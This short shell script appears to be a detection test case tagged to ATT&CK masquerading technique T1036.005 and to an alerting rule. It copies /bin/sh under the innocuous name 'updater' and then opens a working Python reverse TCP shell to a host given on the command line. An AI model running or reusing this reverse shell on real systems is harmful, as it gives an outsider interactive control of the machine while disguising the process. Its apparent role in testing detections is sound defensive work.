#!/bin/sh
# @file renamed-shell.sh
# @brief A copy of sh under a name that says nothing, started on a connection: the name of a program never decides.
# @author Santiago Caicedo
#
# source: masquerading (ATT&CK T1036.005) applied to the python shell
# mode: reverse-tcp
# needs: python3
# expect: alert
# rule: R1
# severity: high

dir=$(mktemp -d) || exit 1
cp /bin/sh "$dir/updater" || exit 1
exec python3 -c 'import socket,os,sys;s=socket.socket();s.connect((sys.argv[1],int(sys.argv[2])));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];os.execl(sys.argv[3],"updater","-i")' "$1" "$2" "$dir/updater"
